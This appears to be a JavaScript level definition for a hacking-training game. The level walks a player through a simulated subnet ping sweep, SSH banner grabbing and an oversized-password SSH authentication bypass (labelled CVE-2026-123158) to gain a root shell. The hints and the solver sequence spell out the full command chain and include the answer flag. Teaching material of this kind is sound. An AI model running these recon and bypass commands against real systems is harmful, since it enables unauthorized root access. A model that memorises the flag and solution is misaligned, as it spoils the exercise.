export const level03 = {
  id: 'level-03',
  title: 'Level 3 — Internal Subnet Recon & SSH Authentication Bypass (CVE-2026-123158)',
  shortTitle: 'Level 3: SSH Auth Bypass',
  difficulty: 'Intermediate',
  estimatedTime: '10–15 minutes',
  subnet: '10.10.2.0/24',
  description:
    'Sweep secondary internal subnet 10.10.2.0/24 to discover active target hosts. Fingerprint the OpenSSH daemon and underlying Alpine/musl C-library stack, generate an oversized password payload (256+ characters) to trigger CVE-2026-123158 (SSHole logic bug), and bypass password authentication to spawn a root shell.',

  nodes: [
    {
      id: 'attacker-1',
      name: 'attacker-1 (kali-lite)',
      role: 'attacker',
      ip: '10.10.1.10',
      mac: '52:54:00:10:10:10',
      accessible: true,
      description: 'Your workstation with interactive terminal access & curated security tooling.',
      rootChildren: {
        'notes.txt': {
          type: 'file',
          content: "Attacker Workstation (attacker-1) — Kali Lite Edition\nSecondary Target Subnet: 10.10.2.0/24\nObjective: Sweep secondary subnet, fingerprint the target OpenSSH daemon & musl C-library build, generate an oversized password payload, and bypass SSH authentication (CVE-2026-123158).\n",
        },
        'tools': {
          type: 'dir',
          children: {
            'pivot.sh': { type: 'file', content: '#!/bin/sh\nnmap -sn 10.10.2.0/24\n' },
          },
        },
      },
    },
    {
      id: 'target-1',
      name: 'target-1 (web-pivot-node)',
      role: 'target',
      ip: '10.10.1.20',
      mac: '52:54:00:10:10:20',
      accessible: false,
      blackBox: true,
      exposedPort: 8080,
      serviceName: 'HTTP Pivot Gateway',
      description: 'Discovered perimeter target host acting as gateway between 10.10.1.0/24 and 10.10.2.0/24.',
    },
    {
      id: 'target-2',
      name: 'target-2 (alpine-sshole-node)',
      role: 'target',
      ip: '10.10.2.20',
      mac: '52:54:00:10:10:50',
      accessible: false,
      blackBox: true,
      exposedPort: 22,
      serviceName: 'OpenSSH Daemon (musl/alpine)',
      description: 'Internal target node running OpenSSH 9.2p1 on Alpine Linux (musl libc without PAM).',
    },
  ],

  objective: {
    summary: '1. Sweep subnet 10.10.2.0/24 for live target hosts. 2. Fingerprint OpenSSH & musl libc build. 3. Construct an oversized password payload. 4. Bypass SSH authentication to spawn a root shell.',
    targetId: 'target-2',
    targetIp: '10.10.2.20',
    targetPort: 22,
    expectedFlag: 'FLAG{ssh0l3_musl_crypt_byp4ss_f8e2}',
  },

  solverMetadata: {
    subtitle: '// EXECUTES REAL SSH AUTH-BYPASS COMMANDS IN ATTACKER PTY',
    modalSubtitle: 'Real-Time Network Recon & SSHole Exploitation Sequence',
    modalConfirmMessage: "CONFIRMATION REQUIRED: This will send network reconnaissance, C-library banner fingerprinting, oversized password payload generation, and SSH auth-bypass commands into attacker-1's PTY serial interface.",
    modalConfirmText: 'RUN RECON & SSHOLE EXPLOIT',
    completeTitle: 'LEVEL 3 RECON & SSHOLE EXPLOITATION ACCOMPLISHED',
    completeDesc: 'You have successfully bypassed SSH password authentication via the musl crypt() logic bug and established root shell access for Level 3.',
  },

  hints: [
    {
      id: 1,
      title: 'Hint 1: Secondary Subnet Recon (Ping Sweep)',
      text: 'Sweep secondary internal network range 10.10.2.0/24 to discover active target host IP addresses: run `nmap -sn 10.10.2.0/24` in your terminal.',
      toolRef: 'nmap',
    },
    {
      id: 2,
      title: 'Hint 2: Distro & Service Banner Fingerprinting',
      text: 'Audit exposed TCP port 22 on the discovered target host to inspect the OpenSSH version and C-library build string: run `nc -v <target-ip> 22`.',
      toolRef: 'nc',
    },
    {
      id: 3,
      title: 'Hint 3: Oversized Password Payload Generation (CVE-2026-123158)',
      text: 'On Alpine Linux builds compiled against musl libc without PAM, musl\'s `crypt()` function returns `*` for passwords exceeding 256 bytes. Use Python 3 to generate an oversized payload string: run `python3 -c \'print("A"*300)\'`.',
      toolRef: 'cve-2026-123158',
    },
    {
      id: 4,
      title: 'Hint 4: SSH Password Authentication Bypass',
      text: 'Authenticate over SSH using the oversized payload string as the password: run `sshpass -p $(python3 -c \'print("A"*300)\') ssh root@<target-ip>` or supply an oversized payload (256+ bytes) at the password prompt to trigger CVE-2026-123158.',
      toolRef: 'ssh',
    },
  ],

  solverSequence: [
    {
      step: 1,
      name: 'Secondary Subnet Liveness Sweep (nmap)',
      command: 'nmap -sn 10.10.2.0/24',
      hintCommand: 'nmap -sn <subnet-range>',
      explanation: 'Perform a ping sweep across secondary internal subnet 10.10.2.0/24 to discover active internal host IP addresses.',
      expectedPattern: /Nmap scan report for 10\.10\.2\.20|Host is up/i,
    },
    {
      step: 2,
      name: 'Distro & Service Banner Fingerprinting (musl/alpine)',
      command: 'nc -v 10.10.2.20 22',
      hintCommand: 'nc -v <target-ip> 22',
      explanation: 'Audit internal TCP port 22 on discovered target host to fingerprint OpenSSH version and musl/alpine C-library stack.',
      expectedPattern: /SSH-2\.0-OpenSSH_9\.2p1-musl-alpine|open|connected/i,
    },
    {
      step: 3,
      name: 'Oversized Password Payload Construction (python3)',
      command: 'python3 -c \'print("A"*300)\'',
      hintCommand: 'python3 -c \'print("A"*<length>)\'',
      explanation: 'Use Python 3 to generate an oversized password payload (256+ bytes) to trigger the musl crypt() \'*\' truncation logic bug.',
      expectedPattern: /AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/i,
    },
    {
      step: 4,
      name: 'SSH Auth-Bypass & Root Shell Access (CVE-2026-123158)',
      command: 'sshpass -p $(python3 -c \'print("A"*300)\') ssh root@10.10.2.20',
      hintCommand: 'ssh <user>@<target-ip>',
      explanation: 'Transmit the oversized password payload to trigger CVE-2026-123158, bypass shadow password hashing, and spawn a root shell.',
      expectedPattern: /FLAG\{ssh0l3_musl_crypt_byp4ss_f8e2\}|Welcome to OpenSSH|root@target-2/i,
    },
  ],
};
